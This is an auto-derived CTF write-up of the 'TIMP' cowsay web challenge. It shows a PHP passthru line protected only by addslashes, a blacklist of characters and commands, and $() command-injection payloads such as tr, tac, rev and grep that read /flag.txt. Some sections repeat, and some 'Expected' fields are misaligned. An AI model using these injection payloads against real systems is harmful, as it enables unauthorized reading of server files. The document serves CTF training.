# TIMP (The Unhackable Talking Cow Terminal)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B184BC9312CAA0DB`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/25 - TIMP/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/25%20-%20TIMP/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to TIMP (The Unhackable Talking Cow Terminal). Its only purpose is to make a cow say things :) Can you read the flag? ...Of course not. But you can try! The flag is located at /flag.txt The web terminal allows making a cow speak using cowsay. The goal is to read /flag.txt while bypassing a blacklist of commands and characters.

## Concept

The backend applies the following filters: Blocked characters: #@%^&*_+[]:>?~\\ Maximum length: 70 characters Blocked keywords: cat, head, tail, od, less, hexdump, echo, sudo Spaces: blocked outside the cowsay path Output truncated to 10 chars when executed via exec()

## Objective

Reproduce the documented solution for TIMP (The Unhackable Talking Cow Terminal) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Vulnerability — Command injection via `cowsay
- 3. Exploit
- 3. Exploit (command 2)

## Phases

### exploitation: 2. Vulnerability — Command injection via `cowsay`

The cowsay path is the only one that uses passthru() (full output, not truncated) and builds the command like this: addslashes only escapes ", ' and \, but does not prevent shell command substitution $(). It is therefore possible to inject arbitrary commands inside the double quotes.

```php
$result = passthru('cowsay "'.addslashes($str).'"');
```

**Expected:** output, not truncated) and builds the command like this: addslashes only escapes ", ' and \, but does not prevent shell command substitution $().

### exploitation: 3. Exploit

To read /flag.txt without using cat or other blocked binaries, use tr in passthrough mode: tr a a translates a to a, effectively copying stdin to stdout (like cat) while not being blacklisted. The server constructs: The shell executes the substitution first; the content of /flag.txt becomes the argument to cowsay and is printed inside the cow. Other valid alternatives include:

Documented artifact:
cowsay "$(tr a a </flag.txt)"

**Expected:** cowsay "$(tac /flag.txt)"
cowsay "$(rev /flag.txt)"
cowsay "$(grep . /flag.txt)"

### exploitation: 3. Exploit (command 2)

To read /flag.txt without using cat or other blocked binaries, use tr in passthrough mode: tr a a translates a to a, effectively copying stdin to stdout (like cat) while not being blacklisted. The server constructs: The shell executes the substitution first; the content of /flag.txt becomes the argument to cowsay and is printed inside the cow. Other valid alternatives include:

```bash
cowsay "$(tr a a </flag.txt)"
```

**Expected:** cowsay "$(tac /flag.txt)"
cowsay "$(rev /flag.txt)"
cowsay "$(grep . /flag.txt)"

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/25 - TIMP/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/25%20-%20TIMP/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
